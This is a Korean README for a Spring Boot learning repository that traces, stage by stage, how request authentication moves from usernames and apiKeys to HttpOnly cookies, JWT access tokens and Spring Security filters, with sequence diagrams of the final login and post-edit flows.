# auth — 스프링부트 인증/인가 학습 저장소

[slog 14181 「스프링부트, 인증, 인가」](https://www.slog.gg/p/14181) 1부(API KEY), 2부(HTTP ONLY 쿠키), 3부(Access Token), 4부(스프링 시큐리티) 끝까지 **1~132강**을 반영한 저장소입니다.
기반 코드는 [jhs512/p-14172-2 `068`](https://github.com/jhs512/p-14172-2/tree/068),
비교 기준은 강사 저장소 [jhs512/p-14181-2](https://github.com/jhs512/p-14181-2) 입니다.

인증 수단이 **username → username+password → apiKey → 로그인으로 apiKey 발급 → Authorization 헤더** 로
진화하고, 그 위에 **인가(작성자 본인만 수정·삭제)** 를 붙인 뒤 인증 코드를 **`Rq`** 로 모으고,
권한 체크를 **엔티티**로 옮기고, 브라우저를 위한 **HttpOnly 쿠키** 인증과 로그아웃을 더한 뒤, DB 조회 없이 검증할 수 있는 **JWT 액세스 토큰**을 도입하고, 토큰만으로 회원 객체를 만들어 **SQL 0회 인증**과 만료 시 **자동 재발급**을 완성한 뒤,
관리자 API 로 "액션마다 인증·인가 `if` 문" 의 한계를 드러내고 **스프링 시큐리티**·**BCrypt**·**커스텀 인증 필터**를 준비한 뒤,
필터의 인증 결과를 **`SecurityContext`** 로 시큐리티에 알려 인가를 컨트롤러의 `if` 문에서 **`SecurityConfig` 의 선언**으로 옮기고,
마지막으로 **시큐리티의 Principal 을 회원 정보의 유일한 출처**로 삼아 오류 JSON(Jackson)·테스트(`@WithUserDetails`)·쿠키(`Secure`·`SameSite`)·CORS 를 시큐리티에 맞춰 정리하는 과정을 커밋 하나하나로 남겼습니다.
각 단계마다 **핵심 코드 · 코드 읽기 · 남은 문제**를 정리해서, README 만 따라 읽어도 흐름이 잡히도록 했습니다.

| 구간 | 강의 | 스펙 | 계획 | 태그 |
|---|---|---|---|---|
| V1 · API KEY | 1~17강 | [`SPEC.md`](SPEC.md) | [`tasks/plan.md`](tasks/plan.md) | `001`~`010` |
| V2 · 회원가입 · 로그인 · 헤더 · 인가 · Rq | 18~34강 | [`SPEC-V2.md`](SPEC-V2.md) | [`tasks/plan-v2.md`](tasks/plan-v2.md) | `011`~`017` (Part A, 18~24강), `018`~`027` (Part B, 25~34강) |
| V3 · Rq 싱글톤 · 엔티티 권한 · 내 정보 · HttpOnly 쿠키 | 35~52강 | [`SPEC-V3.md`](SPEC-V3.md) | [`tasks/plan-v3.md`](tasks/plan-v3.md) | `028`~`039` (Part A 35~40강 `029`~`034`, Part B 41~52강 `035`~`038`) |
| V4 · 샘플 apiKey · 로그아웃 · Swagger 인증 · JWT 액세스 토큰 | 53~75강 | [`SPEC-V4.md`](SPEC-V4.md) | [`tasks/plan-v4.md`](tasks/plan-v4.md) | `040`~`054` (Part A 53~59강 `041`~`045`, Part B 60~75강 `046`~`053`) |
| V5 · 토큰 고속 인증 · 재발급 · 관리자 API · 스프링 시큐리티 준비 | 76~112강 | [`SPEC-V5.md`](SPEC-V5.md) | [`tasks/plan-v5.md`](tasks/plan-v5.md) | `055`~`074` (Part A 76~89강 `056`~`062`, Part B 90~112강 `063`~`073`) |
| V6 · SecurityContext · 선언적 인가 · Rq 정리 | 113~122강 | [`SPEC-V6.md`](SPEC-V6.md) | [`tasks/plan-v6.md`](tasks/plan-v6.md) | `077`~`086` (구현 `078`~`085`) |
| V7 · Principal 복원 · Jackson · @WithUserDetails · 쿠키 · CORS | 123~132강 | [`SPEC-V7.md`](SPEC-V7.md) | [`tasks/plan-v7.md`](tasks/plan-v7.md) | `090`~`103` (구현 `091`~`102`, `087`~`089` 는 흐름도 docs) |

작업 흐름(스펙 → 이슈 → 빌드, 커밋·주석·README 규칙)은 [`CLAUDE.md`](CLAUDE.md) 에 정리했습니다.

## 목차

- [한눈에 보기](#한눈에-보기)
  - [인증 수단의 진화](#인증-수단의-진화)
  - [로그인부터 글 수정까지의 흐름](#로그인부터-글-수정까지의-흐름)
  - [응답 양식: RsData 와 resultCode](#응답-양식-rsdata-와-resultcode)
- [직접 실행해 보기](#직접-실행해-보기)
  - [1. 실행](#1-실행)
  - [2. 회원가입 · 로그인으로 apiKey 받기 (Swagger UI)](#2-회원가입--로그인으로-apikey-받기-swagger-ui)
  - [3. Postman 으로 글·댓글 요청](#3-postman-으로-글댓글-요청)
  - [4. curl 로 확인](#4-curl-로-확인)
  - [5. (참고) H2 콘솔에서 apiKey 직접 보기](#5-참고-h2-콘솔에서-apikey-직접-보기)
- [단계별 태그로 이동하기](#단계별-태그로-이동하기)
- [단계 요약표](#단계-요약표)
- [001 · 스펙과 구현 계획](#001--스펙과-구현-계획)
- [002 · 068 기반 코드 가져오기](#002--068-기반-코드-가져오기)
- [003 · Member 엔티티와 샘플 회원](#003--member-엔티티와-샘플-회원)
- [004 · 글·댓글 작성자와 DTO](#004--글댓글-작성자와-dto)
- [005 · username 으로 요청자 식별](#005--username-으로-요청자-식별)
- [006 · password 로 사칭 방지](#006--password-로-사칭-방지)
- [007 · ServiceException 으로 오류 응답 통일](#007--serviceexception-으로-오류-응답-통일)
- [008 · apiKey 인증](#008--apikey-인증)
- [009 · 정리: 강의 코드와 다른 점](#009--정리-강의-코드와-다른-점)
- [012 · 회원가입 API](#012--회원가입-api)
- [013 · 중복 체크를 서비스로 (리팩토링)](#013--중복-체크를-서비스로-리팩토링)
- [014 · 로그인 API — apiKey 발급](#014--로그인-api--apikey-발급)
- [015 · Postman 콜렉션 변수 apiKey 자동 갱신](#015--postman-콜렉션-변수-apikey-자동-갱신)
- [016 · Authorization: Bearer 헤더](#016--authorization-bearer-헤더)
- [017 · 정리: V2 강의 코드와 다른 점](#017--정리-v2-강의-코드와-다른-점)
- [019 · 헤더 누락도 RsData 로 (MissingRequestHeaderException)](#019--헤더-누락도-rsdata-로-missingrequestheaderexception)
- [020 · Postman: 인증정보 상속 (콜렉션 → 폴더 → 요청)](#020--postman-인증정보-상속-콜렉션--폴더--요청)
- [021 · 글 수정: 인증 + 인가(작성자 본인만)](#021--글-수정-인증--인가작성자-본인만)
- [022 · 글 삭제: 인증 + 인가](#022--글-삭제-인증--인가)
- [023 · 댓글 작성: 작성자 = 요청자](#023--댓글-작성-작성자--요청자)
- [024 · 댓글 수정·삭제: 인증 + 인가](#024--댓글-수정삭제-인증--인가)
- [025 · Rq: @RequestScope 빈과 프록시](#025--rq-requestscope-빈과-프록시)
- [026 · 인증 로직을 Rq.getActor() 로 모으기](#026--인증-로직을-rqgetactor-로-모으기)
- [027 · 정리: V2 Part B 강의 코드와 다른 점](#027--정리-v2-part-b-강의-코드와-다른-점)
- [029 · Rq 를 싱글톤으로 (@RequestScope 제거)](#029--rq-를-싱글톤으로-requestscope-제거)
- [030 · 권한 체크를 엔티티로 (삭제는 403-2)](#030--권한-체크를-엔티티로-삭제는-403-2)
- [031 · 401-1 "로그인 후 이용해주세요."](#031--401-1-로그인-후-이용해주세요)
- [032 · 글 권한 메시지에 글 번호 + 글 인증·인가 테스트 보강](#032--글-권한-메시지에-글-번호--글-인증인가-테스트-보강)
- [033 · 댓글 권한 메시지에 댓글 번호 + 댓글 인증·인가 테스트 보강](#033--댓글-권한-메시지에-댓글-번호--댓글-인증인가-테스트-보강)
- [034 · 내 정보 API (GET /api/v1/members/me)](#034--내-정보-api-get-apiv1membersme)
- [2부 · HTTP ONLY 쿠키 — 왜 쿠키인가 (41~47강)](#2부--http-only-쿠키--왜-쿠키인가-4147강)
- [035 · 로그인 성공 시 apiKey 쿠키 (Rq.setCookie)](#035--로그인-성공-시-apikey-쿠키-rqsetcookie)
- [036 · 쿠키에 Path=/, HttpOnly](#036--쿠키에-path-httponly)
- [037 · 인증 시 헤더가 없으면 apiKey 쿠키 사용](#037--인증-시-헤더가-없으면-apikey-쿠키-사용)
- [038 · getActor 리팩토링: Rq.getHeader / Rq.getCookieValue](#038--getactor-리팩토링-rqgetheader--rqgetcookievalue)
- [039 · 정리: V3 강의 코드와 다른 점](#039--정리-v3-강의-코드와-다른-점)
- [041 · 샘플 회원 apiKey = username](#041--샘플-회원-apikey--username)
- [042 · AppConfig: 운영 모드가 아닐 때만](#042--appconfig-운영-모드가-아닐-때만)
- [043 · 로그아웃 (쿠키 삭제)](#043--로그아웃-쿠키-삭제)
- [044 · Swagger Authorize 버튼 (@SecurityScheme)](#044--swagger-authorize-버튼-securityscheme)
- [045 · 쿠키 삭제 리팩토링 (setCookie 빈 값 = 삭제)](#045--쿠키-삭제-리팩토링-setcookie-빈-값--삭제)
- [3부 · Access Token(JWT) — 왜 JWT 인가 (60~63강)](#3부--access-tokenjwt--왜-jwt-인가-6063강)
- [046 · jjwt + AuthTokenService + JWT 생성](#046--jjwt--authtokenservice--jwt-생성)
- [047 · Ut.jwt.toString](#047--utjwttostring)
- [048 · AuthTokenService.genAccessToken](#048--authtokenservicegenaccesstoken)
- [049 · JWT 검증·payload 추출 (Ut.jwt.isValid / payload)](#049--jwt-검증payload-추출-utjwtisvalid--payload)
- [050 · AuthTokenService.payload](#050--authtokenservicepayload)
- [051 · 시크릿 키·만료기간을 설정 파일로](#051--시크릿-키만료기간을-설정-파일로)
- [052 · 로그인 시 accessToken 발급, 로그아웃 시 삭제](#052--로그인-시-accesstoken-발급-로그아웃-시-삭제)
- [053 · getActor: accessToken 우선, apiKey 필수](#053--getactor-accesstoken-우선-apikey-필수)
- [054 · 정리: V4 강의 코드와 다른 점](#054--정리-v4-강의-코드와-다른-점)
- [V5 · Part A — 액세스 토큰 고속 인증 · 재발급 (76~89강)](#v5--part-a--액세스-토큰-고속-인증--재발급-7689강)
- [3부 계속 · 지금까지의 JWT 와 리프레시 토큰 (76~80강)](#3부-계속--지금까지의-jwt-와-리프레시-토큰-7680강)
- [056 · accessToken 이 유효하면 apiKey 가 틀려도 글 작성 성공](#056--accesstoken-이-유효하면-apikey-가-틀려도-글-작성-성공)
- [057 · DB 조회 없이 accessToken 으로 회원 객체 생성](#057--db-조회-없이-accesstoken-으로-회원-객체-생성)
- [058 · 글 작성 응답의 작성자 이름 — findById (임시)](#058--글-작성-응답의-작성자-이름--findbyid-임시)
- [059 · JWT claims 에 name 추가, 글 작성은 다시 rq.getActor() 만](#059--jwt-claims-에-name-추가-글-작성은-다시-rqgetactor-만)
- [060 · 내 정보는 최신성 보장 — findById](#060--내-정보는-최신성-보장--findbyid)
- [061 · 액세스 토큰이 무효하면 apiKey 로 재발급 (응답 헤더 + 쿠키)](#061--액세스-토큰이-무효하면-apikey-로-재발급-응답-헤더--쿠키)
- [062 · 실제 만료 → 재발급 확인 (Postman 응답 헤더로 토큰 갱신)](#062--실제-만료--재발급-확인-postman-응답-헤더로-토큰-갱신)
- [V5 · Part B — 스프링 시큐리티 도입 준비 (90~112강)](#v5--part-b--스프링-시큐리티-도입-준비-90112강)
- [063 · 관리자용 회원 다건조회 GET /api/v1/adm/members](#063--관리자용-회원-다건조회-get-apiv1admmembers)
- [064 · 내 정보 응답 간소화 (MemberWithUsernameDto, RsData 없이)](#064--내-정보-응답-간소화-memberwithusernamedto-rsdata-없이)
- [065 · 관리자용 회원 단건조회 GET /api/v1/adm/members/{id}](#065--관리자용-회원-단건조회-get-apiv1admmembersid)
- [066 · 관리자 API 는 관리자만 — Member.isAdmin(), 403-1](#066--관리자-api-는-관리자만--memberisadmin-403-1)
- [067 · 관리자용 글 수 GET /api/v1/adm/posts/count](#067--관리자용-글-수-get-apiv1admpostscount)
- [068 · 스프링 시큐리티 도입 + SecurityConfig (전부 허용, CSRF off, H2 iframe)](#068--스프링-시큐리티-도입--securityconfig-전부-허용-csrf-off-h2-iframe)
- [069 · 비밀번호 암호화 (BCrypt, checkPassword)](#069--비밀번호-암호화-bcrypt-checkpassword)
- [070 · CustomAuthenticationFilter 를 시큐리티 체인에 끼우기 (로그 레벨 DEBUG)](#070--customauthenticationfilter-를-시큐리티-체인에-끼우기-로그-레벨-debug)
- [071 · 필터가 apiKey·accessToken 을 읽는다 + PasswordEncoder 를 AppConfig 로 (순환참조 해결)](#071--필터가-apikeyaccesstoken-을-읽는다--passwordencoder-를-appconfig-로-순환참조-해결)
- [072 · 인증 정보가 없는 요청은 필터가 그냥 통과시킨다](#072--인증-정보가-없는-요청은-필터가-그냥-통과시킨다)
- [073 · 필터에서 인증·재발급, 실패하면 필터가 JSON 응답 (입구컷)](#073--필터에서-인증재발급-실패하면-필터가-json-응답-입구컷)
- [074 · 정리: V5 강의 코드와 다른 점](#074--정리-v5-강의-코드와-다른-점)
- [V6 — 스프링 시큐리티로 인증 결과 전달 · 선언적 인가 (113~122강)](#v6--스프링-시큐리티로-인증-결과-전달--선언적-인가-113122강)
- [078 · 필터 인증 성공을 SecurityContextHolder 에 알린다](#078--필터-인증-성공을-securitycontextholder-에-알린다)
- [079 · SecurityUser — 회원 id·name 을 담는 시큐리티 사용자](#079--securityuser--회원-idname-을-담는-시큐리티-사용자)
- [080 · 관리자는 ROLE_ADMIN 권한](#080--관리자는-role_admin-권한)
- [081 · /api/\*/adm/\*\* 은 hasRole("ADMIN") — 시큐리티 기본 실패 응답 재현](#081--apiadm-은-hasroleadmin--시큐리티-기본-실패-응답-재현)
- [082 · 시큐리티 인증·인가 실패 응답을 RsData JSON 으로](#082--시큐리티-인증인가-실패-응답을-rsdata-json-으로)
- [083 · 관리자 액션의 수동 인가 코드 제거](#083--관리자-액션의-수동-인가-코드-제거)
- [084 · 로그인 필요 API 를 선언적으로 (/api/\*/\*\* authenticated)](#084--로그인-필요-api-를-선언적으로-api-authenticated)
- [085 · Rq.getActor() 는 필터가 넣은 회원을 꺼내기만 (@RequestScope)](#085--rqgetactor-는-필터가-넣은-회원을-꺼내기만-requestscope)
- [086 · 정리: V6 강의 코드와 다른 점](#086--정리-v6-강의-코드와-다른-점)
- [V7 — 시큐리티 마무리: Principal 로 회원 복원 · Jackson · @WithUserDetails · 쿠키 · CORS (123~132강)](#v7--시큐리티-마무리-principal-로-회원-복원--jackson--withuserdetails--쿠키--cors-123132강)
- [091 · Rq.getActor() 는 시큐리티 Principal 로부터 회원 복원 (@RequestScope 제거)](#091--rqgetactor-는-시큐리티-principal-로부터-회원-복원-requestscope-제거)
  - [124강 · SecurityContext 는 요청마다 따로 (설명 강의)](#124강--securitycontext-는-요청마다-따로-설명-강의)
- [092 · 필터의 오류 JSON 을 Jackson 으로 (ObjectMapper 주입)](#092--필터의-오류-json-을-jackson-으로-objectmapper-주입)
- [093 · 시큐리티 401/403 JSON 도 Jackson 으로](#093--시큐리티-401403-json-도-jackson-으로)
- [094 · Ut.json.toString — 어디서든 JSON 화](#094--utjsontostring--어디서든-json-화)
- [095 · Ut.json 이 스프링 부트의 ObjectMapper 를 쓴다 (AppConfig 를 바라보는 구조)](#095--utjson-이-스프링-부트의-objectmapper-를-쓴다-appconfig-를-바라보는-구조)
- [096 · Ut 가 AppConfig 를 모르게 (AppConfig 가 넣어 준다)](#096--ut-가-appconfig-를-모르게-appconfig-가-넣어-준다)
- [097 · 액션 @Operation·@Transactional 점검을 테스트로](#097--액션-operationtransactional-점검을-테스트로)
- [098 · REST API 에서 안 쓰는 시큐리티 기능 끄기](#098--rest-api-에서-안-쓰는-시큐리티-기능-끄기)
- [099 · CustomUserDetailsService + @WithUserDetails (관리자 테스트)](#099--customuserdetailsservice--withuserdetails-관리자-테스트)
- [100 · 나머지 테스트에도 @WithUserDetails](#100--나머지-테스트에도-withuserdetails)
- [101 · 쿠키 Secure·SameSite=Strict·Max-Age=1년](#101--쿠키-securesamesitestrictmax-age1년)
- [102 · CORS 를 시큐리티로, WebMvcConfig 삭제](#102--cors-를-시큐리티로-webmvcconfig-삭제)
- [103 · 정리: V7 강의 코드와 다른 점](#103--정리-v7-강의-코드와-다른-점)
- [자주 헷갈리는 점](#자주-헷갈리는-점)

---

## 한눈에 보기

### 인증 수단의 진화

서버(스프링부트)는 **기억력이 없습니다.** 요청 하나만 보고는 누가 보냈는지 모르기 때문에,
요청 안에 "나는 누구다"라는 **신분 정보**를 실어 보내야 합니다. 그 신분 정보가 단계마다 이렇게 바뀝니다.

| 단계 | 요청 | 서버가 하는 일 | 남은 문제 |
|---|---|---|---|
| [004](#004--글댓글-작성자와-dto) | `POST /api/v1/posts` | 작성자를 **user1 로 고정** | 누가 보내도 user1 |
| [005](#005--username-으로-요청자-식별) | `?username=user1` | username 으로 회원 조회 | **사칭 가능** (남의 username 만 알면 됨) |
| [006](#006--password-로-사칭-방지) | `?username=user1&password=1234` | 비밀번호까지 비교 | 오류 양식 제각각 (404 / 500) |
| [007](#007--serviceexception-으로-오류-응답-통일) | (같음) | 실패를 `ServiceException` → **401** 로 통일 | 개인정보가 매 요청마다 네트워크를 탐 |
| [008](#008--apikey-인증) | `?apiKey=3f2b8c1e-...` | apiKey 로 회원 조회 | apiKey 를 사람이 외우기 어려움 |
| [012](#012--회원가입-api)~[014](#014--로그인-api--apikey-발급) | `POST /members` → `POST /members/login` | 가입, **로그인하면 apiKey 발급** | 클라이언트가 apiKey 를 들고 다녀야 함 |
| [015](#015--postman-콜렉션-변수-apikey-자동-갱신) | (Postman) | 로그인 응답의 apiKey 를 콜렉션 변수에 자동 저장 | apiKey 가 URL 에 남음 |
| [016](#016--authorization-bearer-헤더) | `Authorization: Bearer 3f2b...` | **헤더**에서 apiKey 추출 | 헤더 누락 응답이 RsData 가 아님 |
| [019](#019--헤더-누락도-rsdata-로-missingrequestheaderexception) | (같음) | 헤더 누락도 RsData `400-1` | 글 작성만 인증, 수정·삭제는 아무나 |
| [021](#021--글-수정-인증--인가작성자-본인만)~[024](#024--댓글-수정삭제-인증--인가) | 글·댓글 작성·수정·삭제에 헤더 | **인증**(401) + **인가**(작성자 본인만, 403) | 같은 인증 코드가 6곳에 복붙 |
| [025](#025--rq-requestscope-빈과-프록시)~[026](#026--인증-로직을-rqgetactor-로-모으기) | (같음) | `Rq.getActor()` 한 곳에서 해석 (401-1/2/3) | 권한 체크는 아직 컨트롤러 4곳 |
| [029](#029--rq-를-싱글톤으로-requestscope-제거)~[033](#033--댓글-권한-메시지에-댓글-번호--댓글-인증인가-테스트-보강) | (같음) | `Rq` 싱글톤, 권한 체크는 **엔티티**(403-1 수정 / 403-2 삭제) | 브라우저는 apiKey 를 어디에 두나 (로컬 스토리지 = XSS 위험) |
| [034](#034--내-정보-api-get-apiv1membersme) | `GET /members/me` | 지금 요청한 회원 정보 | (같음) |
| [035](#035--로그인-성공-시-apikey-쿠키-rqsetcookie)~[036](#036--쿠키에-path-httponly) | 로그인 응답 `Set-Cookie: apiKey=...; Path=/; HttpOnly` | 서버가 브라우저에 **HttpOnly 쿠키**를 심는다 | 서버가 쿠키를 아직 안 읽음 |
| [037](#037--인증-시-헤더가-없으면-apikey-쿠키-사용)~[038](#038--getactor-리팩토링-rqgetheader--rqgetcookievalue) | `Authorization` 헤더 **또는** `Cookie: apiKey=...` | 헤더 우선, 없으면 쿠키 | 테스트할 때마다 로그인해서 UUID 복사 |
| [041](#041--샘플-회원-apikey--username)~[042](#042--appconfig-운영-모드가-아닐-때만) | `Authorization: Bearer user1` | 샘플 회원 apiKey = username (운영 제외) | 로그아웃이 없다 (HttpOnly 쿠키는 JS 로 못 지움) |
| [043](#043--로그아웃-쿠키-삭제)~[045](#045--쿠키-삭제-리팩토링-setcookie-빈-값--삭제) | `DELETE /members/logout` | 서버가 쿠키를 **지금 만료**로 덮어씀, Swagger Authorize 버튼 | 인증마다 apiKey 로 **SELECT** |
| [046](#046--jjwt--authtokenservice--jwt-생성)~[051](#051--시크릿-키만료기간을-설정-파일로) | (서버 내부) | JWT 생성·검증(`Ut.jwt`, `AuthTokenService`), 시크릿·20분 설정 | 아직 발급·사용하지 않음 |
| [052](#052--로그인-시-accesstoken-발급-로그아웃-시-삭제)~[053](#053--getactor-accesstoken-우선-apikey-필수) | `Bearer {apiKey} {accessToken}` **또는** 쿠키 2개 | 로그인 때 JWT 발급, **accessToken 우선**·apiKey 필수 | 유효 토큰도 아직 `findById` SELECT, 만료 시 재발급 없음 |
| [056](#056--accesstoken-이-유효하면-apikey-가-틀려도-글-작성-성공)~[059](#059--jwt-claims-에-name-추가-글-작성은-다시-rqgetactor-만) | (같음) | 유효한 토큰이면 payload 로 `new Member(id, username, name)` — **DB 조회 0회** | 토큰 속 정보는 발급 시점의 값, 만료되면 매번 apiKey SELECT |
| [060](#060--내-정보는-최신성-보장--findbyid) | `GET /members/me` | 내 정보만은 `findById` 로 **최신값** | (같음) |
| [061](#061--액세스-토큰이-무효하면-apikey-로-재발급-응답-헤더--쿠키)~[062](#062--실제-만료--재발급-확인-postman-응답-헤더로-토큰-갱신) | `Bearer {apiKey} {만료된 토큰}` | apiKey 로 확인 후 **새 토큰 재발급** (응답 헤더 `Authorization` + 쿠키) | 인증·인가가 컨트롤러 액션마다 `if` 문 |
| [063](#063--관리자용-회원-다건조회-get-apiv1admmembers)~[067](#067--관리자용-글-수-get-apiv1admpostscount) | `GET /api/v1/adm/**` + `Bearer admin` | 관리자 API, `isAdmin()` 아니면 **403-1** | 같은 `if` 문이 관리자 API 마다 반복 |
| [068](#068--스프링-시큐리티-도입--securityconfig-전부-허용-csrf-off-h2-iframe)~[069](#069--비밀번호-암호화-bcrypt-checkpassword) | (같음) | **스프링 시큐리티** 도입(일단 전부 허용), 비밀번호 **BCrypt** | 시큐리티는 우리 토큰을 모른다 |
| [070](#070--customauthenticationfilter-를-시큐리티-체인에-끼우기-로그-레벨-debug)~[073](#073--필터에서-인증재발급-실패하면-필터가-json-응답-입구컷) | (같음) | **`CustomAuthenticationFilter`** 가 컨트롤러 전에 인증·재발급, 틀리면 401 JSON (입구컷) | 시큐리티는 인증 결과를 모른다, 필터와 `Rq` 가 **같은 인증을 두 번** |
| [078](#078--필터-인증-성공을-securitycontextholder-에-알린다)~[080](#080--관리자는-role_admin-권한) | (같음) | 필터가 인증 결과를 **`SecurityContextHolder`** 에 — `SecurityUser`(id·username·name), 관리자면 `ROLE_ADMIN` | 시큐리티는 알기만 하고 아직 막지 않음 |
| [081](#081--apiadm-은-hasroleadmin--시큐리티-기본-실패-응답-재현)~[083](#083--관리자-액션의-수동-인가-코드-제거) | `GET /api/v1/adm/**` | 시큐리티 **`hasRole("ADMIN")`** 이 컨트롤러 앞에서 403-1 / 401-1, 관리자 컨트롤러의 `if` 삭제 | 로그인 필요 API 는 아직 컨트롤러가 확인 |
| [084](#084--로그인-필요-api-를-선언적으로-api-authenticated) | 글·댓글 작성·수정·삭제, 내 정보 | 공개 API 만 `permitAll`, 나머지 **`/api/*/**` authenticated** — 비로그인은 시큐리티가 401-1 | `Rq` 가 같은 인증을 또 함 |
| [085](#085--rqgetactor-는-필터가-넣은-회원을-꺼내기만-requestscope) | (같음) | **인증은 필터 한 곳**, `rq.getActor()` 는 필터가 넣은 회원을 꺼내기만(`@RequestScope`), 재발급 1번 | 회원 정보가 `SecurityUser`·`Rq` 두 곳 |
| [091](#091--rqgetactor-는-시큐리티-principal-로부터-회원-복원-requestscope-제거) | (같음) | 필터는 `SecurityContextHolder` 에만 적고, `rq.getActor()` 는 거기 있는 **`SecurityUser` 로 `Member` 를 복원** — `Rq` 다시 싱글톤 | 오류 JSON 을 문자열로 조립 |
| [092](#092--필터의-오류-json-을-jackson-으로-objectmapper-주입)~[096](#096--ut-가-appconfig-를-모르게-appconfig-가-넣어-준다) | (같음) | 필터·시큐리티의 401/403 JSON 을 **Jackson**(`Ut.json`, 부트의 `ObjectMapper`)으로 — `"data": null` 까지 컨트롤러 오류와 같은 모양 | 안 쓰는 시큐리티 기능(`/logout`, Basic 인증)이 켜져 있음 |
| [098](#098--rest-api-에서-안-쓰는-시큐리티-기능-끄기) | `GET /logout`, `Authorization: Basic ...` | `formLogin`·`logout`·`httpBasic`·`sessionManagement` 끄기 → `/logout` 404, Basic 은 우리 401-2 | 테스트가 `Bearer user1` 헤더를 직접 만듦, `JSESSIONID` 는 여전히 생김 |
| [099](#099--customuserdetailsservice--withuserdetails-관리자-테스트)~[100](#100--나머지-테스트에도-withuserdetails) | (테스트) | `CustomUserDetailsService` + **`@WithUserDetails("user1")`** — 시큐리티 컨텍스트에 바로 로그인 상태를 넣어 테스트 | 쿠키 수명·전송 범위가 기본값 |
| [101](#101--쿠키-securesamesitestrictmax-age1년) | 로그인 응답 `Set-Cookie: ...; Domain=localhost; Max-Age=31536000; Secure; HttpOnly; SameSite=Strict` | 쿠키 1년 유지, **HTTPS·같은 사이트에서만** 전송 | 다른 오리진 프론트는 preflight 에서 401-1 |
| [102](#102--cors-를-시큐리티로-webmvcconfig-삭제) | `OPTIONS /api/v1/posts` + `Origin: http://localhost:3000` | **CORS 를 시큐리티 체인 안에서**(`http.cors`) — preflight 200, 허용 안 된 오리진 403 | `Domain`·허용 오리진이 코드에 고정 (운영 분리는 범위 밖) |

### 로그인부터 글 수정까지의 흐름

최종 단계(102)에서 로그인하고, 그 인증 정보로 글을 수정하는 과정입니다. **인증 → URL 인가 → 작성자 인가** 가 순서대로 일어납니다.
요청은 컨트롤러에 닿기 전에 시큐리티 필터 체인을 지납니다. **`CustomAuthenticationFilter`** 가 신원을 확인해 `SecurityContextHolder` 에 적어 두고(인증, 091 부터 `Rq` 에는 적지 않음),
시큐리티의 **`AuthorizationFilter`** 가 `SecurityConfig` 의 규칙표로 "이 URL 에 들어가도 되나" 를 정합니다(인가). 컨트롤러는 `rq.getActor()` 로 꺼내기만 합니다 — `Rq` 가 시큐리티의 Principal(`SecurityUser`)로 `Member` 를 복원합니다(123강).
앱은 응답 본문의 apiKey·accessToken 을 `Authorization: Bearer {apiKey} {accessToken}` 으로, 브라우저는 서버가 심은 HttpOnly 쿠키 2개를 자동으로 보냅니다.
한 그림에 넣으면 너무 넓어져 글자가 작아지므로 두 그림으로 나눴습니다.

**① 로그인** — 시큐리티 필터 체인은 로그인 요청을 그대로 통과시킵니다 (필터는 인증 정보를 읽지 않고, 인가는 `permitAll`).

```mermaid
sequenceDiagram
    autonumber
    participant C as 클라이언트
    participant S as 시큐리티<br/>필터 체인
    participant MC as ApiV1Member<br/>Controller
    participant MS as MemberService
    participant H as GlobalException<br/>Handler

    C->>S: POST /members/login<br/>{username, password}
    S->>MC: 통과 (permitAll)
    alt 없는 username / 비밀번호 틀림
        MC-->>H: ServiceException 401-1
        H-->>C: 401 (쿠키 없음)
    end
    MC->>MS: genAccessToken(member)
    MS-->>MC: JWT {id, username, name} 20분
    MC-->>C: 200 · apiKey, accessToken<br/>+ HttpOnly 쿠키 2개
    Note over C: 앱: 본문 값 저장<br/>브라우저: 쿠키 자동 저장
```

**② 글 수정** — 인증(필터) → URL 인가(시큐리티) → 작성자 인가(엔티티) 순서입니다. 필터(`F`)·인가 필터(`AZ`)에서 클라이언트로 바로 돌아가는 점선은 **컨트롤러에 가기 전에** 끝나는 응답입니다.

```mermaid
sequenceDiagram
    autonumber
    participant C as 클라이언트
    participant F as Custom<br/>AuthenticationFilter
    participant AZ as Authorization<br/>Filter
    participant PC as ApiV1Post<br/>Controller
    participant RQ as Rq
    participant P as Post

    C->>F: PUT /posts/1<br/>Bearer {apiKey} {accessToken} 또는 쿠키
    Note over F: ① 인증 — 누구인가?
    alt Bearer 형식 아님
        F-->>C: 401-2
    else 토큰 무효 + 없는 apiKey
        F-->>C: 401-3
    end
    Note over F: 토큰 유효 → payload 로 회원 (SQL 0회)<br/>토큰 무효 → apiKey 로 회원 + 새 토큰 발급
    Note over F: SecurityContextHolder 에 SecurityUser<br/>(관리자면 ROLE_ADMIN)
    F->>AZ: 다음 필터로
    Note over AZ: ② URL 인가 — SecurityConfig 규칙표
    alt 익명인데 /api/*/** (authenticated)
        AZ-->>C: 401-1 (EntryPoint)
    else 관리자 URL 인데 ROLE_ADMIN 없음
        AZ-->>C: 403-1 (AccessDeniedHandler)
    end
    AZ->>PC: 통과
    PC->>RQ: rq.getActor()
    Note over RQ: SecurityContextHolder 의<br/>SecurityUser 로 Member 복원
    RQ-->>PC: actor
    PC->>P: checkActorCanModify(actor)
    Note over P: ③ 작성자 인가
    alt 작성자가 아님
        P-->>C: 403-1 (GlobalExceptionHandler)
    end
    PC-->>C: 200-1
```

포인트는 **성공과 실패가 서로 다른 길로 상태코드를 정한다**는 것입니다.

- **성공**: 컨트롤러가 `RsData` 를 *반환* → [`ResponseAspect`](src/main/java/com/back/global/aspect/ResponseAspect.java) 가 resultCode 앞자리로 상태코드를 설정
- **실패**: 컨트롤러(또는 엔티티)가 예외를 *던짐* → 반환값이 없으니 Aspect 는 동작하지 않음 → [`GlobalExceptionHandler`](src/main/java/com/back/global/globalExceptionHandler/GlobalExceptionHandler.java) 가 직접 설정
- **필터의 실패**(073~): 필터는 컨트롤러 바깥이라 `GlobalExceptionHandler` 가 못 잡는다 → [`CustomAuthenticationFilter`](src/main/java/com/back/global/security/CustomAuthenticationFilter.java) 가 401 JSON 을 직접 씀 (092 부터 Jackson 직렬화, `"data": null` 포함)
- **시큐리티 인가의 실패**(082~): [`SecurityConfig`](src/main/java/com/back/global/security/SecurityConfig.java) 의 `AuthenticationEntryPoint`(401-1)·`AccessDeniedHandler`(403-1) 가 JSON 을 직접 씀 (093 부터 Jackson 직렬화, `"data": null` 포함)
- **인증 코드의 위치**: 016~024 는 컨트롤러 메서드마다(6곳), 026 부터는 [`Rq.getActor()`](src/main/java/com/back/global/rq/Rq.java) 한 곳 (037 부터 헤더 + 쿠키, 053 부터 accessToken 우선, 057 부터 유효 토큰은 DB 조회 없음, 061 부터 재발급).
